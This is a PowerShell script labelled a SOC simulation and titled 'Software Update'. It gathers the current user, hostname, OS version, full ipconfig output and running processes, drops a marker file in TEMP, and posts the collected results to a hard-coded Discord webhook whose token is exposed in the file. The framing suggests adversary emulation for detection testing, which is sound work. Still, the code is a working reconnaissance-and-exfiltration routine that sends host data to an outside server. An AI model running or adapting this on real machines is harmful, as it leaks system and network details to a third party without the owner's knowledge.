
# ==========================================
# SOC Simulation - Software Update
# ==========================================

$SimulationID = "SOC-SIM-001"
$WebhookURL = "https://discord.com/api/webhooks/1403879249550643331/PkMQvk-fo0oxhsXNMTwoTkFMy_gGN6KIfk8NRFnvxgppHDeQTEfAspy-LHw2-K3dKiPb"
$ArtifactPath = "$env:TEMP\soc_simulation_test.txt"

Write-Host "[+] Starting SOC Simulation"

$Results = @()

# 1. User Discovery
Write-Host "`n[1] User Discovery"

$User = whoami
Write-Host $User

$Results += "User: $User"

# 2. Host Discovery
Write-Host "`n[2] Host Discovery"

$Hostname = hostname
Write-Host $Hostname

$Results += "Hostname: $Hostname"

# 3. System Discovery
Write-Host "`n[3] System Discovery"

$System = Get-ComputerInfo |
    Select-Object WindowsProductName, WindowsVersion, OsArchitecture

$System | Format-List

$Results += "OS: $($System.WindowsProductName)"
$Results += "Version: $($System.WindowsVersion)"
$Results += "Architecture: $($System.OsArchitecture)"

# 4. Network Discovery
Write-Host "`n[4] Network Discovery"

$Network = ipconfig /all
$Network

$Results += "Network Configuration:"
$Results += $Network

# 5. Process Discovery
Write-Host "`n[5] Process Discovery"

$Processes = Get-Process |
    Select-Object -First 10 ProcessName, Id

$Processes | Format-Table

$Results += "Process Discovery:"

foreach ($Process in $Processes) {
    $Results += "$($Process.ProcessName) (PID: $($Process.Id))"
}

# 6. File Activity
Write-Host "`n[6] File Activity"

New-Item -Path $ArtifactPath `
    -ItemType File -Force | Out-Null

Set-Content -Path $ArtifactPath `
    -Value "SOC Simulation: $SimulationID"

Write-Host "[+] Test artifact created"

$Results += "Test artifact created: $ArtifactPath"

# 7. Discord Notification
Write-Host "`n[7] Discord Notification"

$Report = @"
**SOC Simulation Report**
Simulation ID: $SimulationID

**Collected Results**
$($Results -join "`n")

Status: Completed
"@

# Split report into messages below Discord's limit
$ChunkSize = 1800
$Chunks = @()

for ($i = 0; $i -lt $Report.Length; $i += $ChunkSize) {
    $Length = [Math]::Min($ChunkSize, $Report.Length - $i)
    $Chunks += $Report.Substring($i, $Length)
}

foreach ($Chunk in $Chunks) {

    $Payload = @{
        username = "SOC Simulation"
        content  = $Chunk
    }

    try {
        $Json = $Payload | ConvertTo-Json -Depth 4 -Compress
        $Body = [System.Text.Encoding]::UTF8.GetBytes($Json)

        Invoke-RestMethod `
            -Uri $WebhookURL `
            -Method Post `
            -ContentType "application/json; charset=utf-8" `
            -Body $Body `
            -ErrorAction Stop

        Write-Host "[+] Discord message sent successfully."
    }
    catch {
        Write-Host "[-] Discord notification failed."
        Write-Host "Error: $($_.Exception.Message)"

        if ($_.Exception.Response) {
            $Response = $_.Exception.Response

            Write-Host "HTTP Status: $([int]$Response.StatusCode)"

            try {
                $Reader = New-Object System.IO.StreamReader(
                    $Response.GetResponseStream()
                )

                Write-Host "Discord Response: $($Reader.ReadToEnd())"
                $Reader.Close()
            }
            catch {
                Write-Host "Could not read server response."
            }
        }
    }
}

Write-Host "`n[+] SOC Simulation completed."
